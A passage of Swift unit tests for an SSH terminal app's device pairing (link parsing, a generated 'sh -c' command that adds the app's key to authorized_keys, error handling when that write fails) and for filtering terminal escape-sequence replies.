        XCTAssertEqual(PairingLink.read(l.replacingOccurrences(of: "&p=ABCD2345", with: ""), code: "ABCD2345", issuedAt: t0, now: t0 + 1), .failure(.otherTry))
        XCTAssertEqual(PairingLink.read("hello", code: "ABCD2345", issuedAt: t0), .failure(.noLink))
        XCTAssertTrue(PairingCode.isWellFormed(PairingCode.make()))
    }
    func testOneLineQuotedOnce() throws {
        let c = try XCTUnwrap(PairingLine.command(publicKey: key, code: "ABCD2345"))
        XCTAssertFalse(c.contains("\n"))
        XCTAssertTrue(c.hasPrefix("sh -c '"))
        XCTAssertTrue(c.hasSuffix("' v-shell '\(key)'"))
        XCTAssertEqual(c.filter { $0 == "'" }.count, 4)
    }
    func testRunsInAShell() throws {
        // Runs the line with sh against a throwaway HOME (Linux branch is forced by PATH without
        // pbcopy only on Linux; on macOS we just check sh accepts the syntax).
        let c = try XCTUnwrap(PairingLine.command(publicKey: key, code: "ABCD2345"))
        let p = Process(); p.executableURL = URL(fileURLWithPath: "/bin/sh")
        if let out = ProcessInfo.processInfo.environment["PAIRING_LINE_OUT"] { try c.write(toFile: out, atomically: true, encoding: .utf8) }
        p.arguments = ["-n", "-c", c]; try p.run(); p.waitUntilExit()
        XCTAssertEqual(p.terminationStatus, 0)
    }
    /// Audit 2026-12-06 L-3: when the key can't be written, the line stops with an error and never
    /// says Done. authorized_keys is made a directory in a throwaway HOME so every write fails.
    func testStopsWhenTheKeyCantBeWritten() throws {
        let c = try XCTUnwrap(PairingLine.command(publicKey: key, code: "ABCD2345"))
        let home = FileManager.default.temporaryDirectory.appendingPathComponent("vshell-pair-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: home.appendingPathComponent(".ssh/authorized_keys"), withIntermediateDirectories: true)
        defer {
            try? FileManager.default.setAttributes([.posixPermissions: 0o700], ofItemAtPath: home.appendingPathComponent(".ssh/authorized_keys").path)
            try? FileManager.default.removeItem(at: home)
        }
        let p = Process(); p.executableURL = URL(fileURLWithPath: "/bin/sh")
        p.environment = ["HOME": home.path, "PATH": "/usr/bin:/bin"]
        // Rebuild argv the way a shell would: sh -c '<script>' v-shell '<key>'.
        let parts = c.components(separatedBy: "'")
        p.arguments = ["-c", parts[1], "v-shell", parts[3]]
        let out = Pipe(); p.standardOutput = out; p.standardError = Pipe()
        try p.run(); p.waitUntilExit()
        let text = String(decoding: out.fileHandleForReading.readDataToEndOfFile(), as: UTF8.self)
        XCTAssertEqual(p.terminationStatus, 1, text)
        XCTAssertTrue(text.contains(PairingLine.Says.cantWrite), text)
        XCTAssertFalse(text.contains("Done"), text)
        XCTAssertFalse(text.contains(PairingLine.Says.keyAdded), text)
    }
}

final class TerminalRepliesTests: XCTestCase {
    private func b(_ s: String) -> [UInt8] { Array(s.utf8) }
    func testQuestionsFromTheServer() {
        XCTAssertTrue(TerminalReplies.asks(b("x\u{1b}[c")))
        XCTAssertTrue(TerminalReplies.asks(b("\u{1b}[>0c\u{1b}[>q")))
        XCTAssertTrue(TerminalReplies.asks(b("\u{1b}]11;?\u{07}")))
        XCTAssertFalse(TerminalReplies.asks(b("\u{1b}[2J\u{1b}[1;1Hhello")))
    }
    func testOnlyAnswersAreHeldBack() {
        XCTAssertTrue(TerminalReplies.isAnswer(b("\u{1b}[?65;4;1;2;6;21;22;17;28c\u{1b}[>65;20;1c")))
        XCTAssertTrue(TerminalReplies.isAnswer(b("\u{1b}P>|SwiftTerm 1.99.1\u{1b}\\")))
        XCTAssertTrue(TerminalReplies.isAnswer(b("\u{1b}]11;rgb:0000/0000/0000\u{07}")))
        // Keys and text pass.
        for k in ["\u{1b}[A", "\u{1b}[1;5C", "\u{1b}[Z", "ls\r", "c", "\u{1b}[200~paste\u{1b}[201~"] {
            XCTAssertFalse(TerminalReplies.isAnswer(b(k)), k)
        }
    }
}
